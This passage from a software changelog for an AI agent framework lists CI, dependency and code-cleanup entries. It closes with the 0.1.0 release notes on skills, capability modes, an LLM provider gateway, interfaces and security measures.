- **Maintenance.** The MCP harness test waits for killed children to be reaped, run
  scratch under `output/` and the repo root is ignored, MCP SDK and hono are updated, and
  the dashboard moves to Next 16.4.1. (#1253, #1257, #1263, #1264)

- CI and housekeeping 2026-10-12 to 2026-10-17: catalog sha refresh (#1198), cached bubblewrap
  `.deb` (#1205, #1231), one parallel shellcheck pass (#1224), CI on Blacksmith runners with small
  checks on GitHub (#1225, #1228, #1236), test suites in 10 parallel lanes (#1238), aeon-agent refs
  moved to aeonfun (#1229).
- Dependency bumps 2026-10-07: `sharp`, `@modelcontextprotocol/sdk`, `proxy-addr`,
  `source-map-js` and an npm_and_yarn group (#1171, #1172, #1173, #1174, #1175). PR numbers for
  entries above that shipped without one: Diel Cloud dashboard onboarding docs (#1163), hosted MCP pointers
  (#1192), Haiku 5.5 (#1189), MiniMax and agent-plugins manifests dropped (#1182, #1187), Claude
  directory listing (#1184, #1188).

- Dependency, CI and toolchain noise (2026-09-29 to 2026-10-02): dependency bumps (#1099, #1102,
  #1103, #1106, #1108, #1109, #1112); dashboard `next` 16.3.8 for the critical `next/og` RCE
  advisory GHSA-vcvr-r3jv-pc5j (#1107) and ESLint 10 (#1111); eyebrow action 0.5.6 (#1104); CI
  coverage gaps closed across the `ci-*` workflows (#1113); GitHub-hosted runners pinned to
  `ubuntu-24.04` ahead of the `ubuntu-latest` move (#1143).

- First repo lint gates: eslint (per app) and shellcheck (whole shell surface),
  both green on the current tree, with two shellcheck false positives suppressed
  with rationale (#962, #963); plus a 400x400 MCP logo for the Cline marketplace
  (#966).

- CI/test/asset noise: HOL AI Plugin Scanner workflow added then dropped same-day
  (#928, #929); unused `docs/assets` images removed and provider/free-aeon docs
  images refreshed (#939, #940); state-store/health-issue test hardening (#942);
  prior in-repo docs-sync of PRs #890-#925 (#926).
- Dead-code sweep from a `ponytail-audit` pass: verified cuts across the CLI,
  dashboard, mcp-server tracing, and scripts, net -444 lines, no behavior change.
  (#886)
- CI: added PR-scoped concurrency to the lint/check workflows so superseded runs
  cancel instead of piling up. (#887)
- Dashboard Dependabot security fix: patched `nanoid` advisories (lockfile-only
  transitive bump, no `package.json` change). (#871)
- Webhook Dependabot batch (undici, `@opentelemetry/core`) plus two CI changes:
  dropped the daily cron from Setup Telegram Commands, and stated the egress-parser
  scope with a lockfile-coverage gate. (#826, #827, #839)
- 2 dependency bumps (wrangler in the webhook; the dashboard group) plus a new CI
  eyebrow capability-integrity gate for skills. (#809, #810, #815)
- CI green-up after the Telegram owner-gate, plus a dashboard PacksPanel
  unique-key fix. (#798, #799)
- Repo-wide cleanup pass across 8 dimensions (dead code, weak types,
  duplication, circular deps). (#757)
- Second code-quality sweep across the dashboard, CLI, mcp-server, and
  harness-adapter — removed dead `opencode`/`GATEWAY` paths and five duplicate
  helpers, tightened weak types (`Record` → miss-aware value types), wired two
  orphaned test suites into CI, and fixed a `bin/install-from-atrium` file mode.
  Circular deps, dead code, and duplication all measured near-zero. (#792)

## [0.1.0] - 2026-07-09

First tagged snapshot — a stable, fully documented point to fork from or pin to.
Pre-1.0: the architecture is settled and the core skill set is production-ready,
but interfaces may still shift before 1.0.

### Added

- **Skill system** — 60 core skills across 6 packs. Each is a self-contained
  `SKILL.md` prompt file with YAML frontmatter (schedule, capability mode,
  required keys, MCP servers); scheduled, chained, or fired by reactive triggers
  through `aeon.yml`.
- **Self-healing loop** — a health skill scores every run 1–5 and files issues on
  degradations; repair skills fix them by PR.
- **Capability modes** — `read-only` skills physically cannot mutate the repo;
  irreversible actions (email, deploy, on-chain transfer) run in-run and fail
  closed.
- **Multi-provider LLM gateway** — an 8-provider cascade
  (`claude → anthropic → openrouter → bankr → usepod → venice → surplus → grok`)
  resolved by priority, plus an optional Grok build harness.
- **Memory & knowledge** — a native OKF knowledge bundle in-place, with
  `memory/topics/` living knowledge, daily logs, and a structured issue tracker.
- **Interfaces** — a local dashboard (config → GitHub secrets/vars), a headless
  CLI, an MCP server exposing skills as Claude tools, a Telegram webhook for ~1s
  interactive control, and multi-channel `notify` (Telegram/Discord/Slack/email/feed).
- **Security** — external content treated as untrusted; secrets kept off the
  command line via `secretcurl` with `{ENV}` placeholders; every skill install is
  security-scanned.
- **Community** — a public template repo with 10 community skill packs listed in
  the registry, installable in one click.

[Unreleased]: https://github.com/aeonfun/diel-cloud/compare/v0.2.0...HEAD
[0.2.0]: https://github.com/aeonfun/diel-cloud/compare/v0.1.1...v0.2.0
[0.1.0]: https://github.com/aeonfun/diel-cloud/releases/tag/v0.1.0
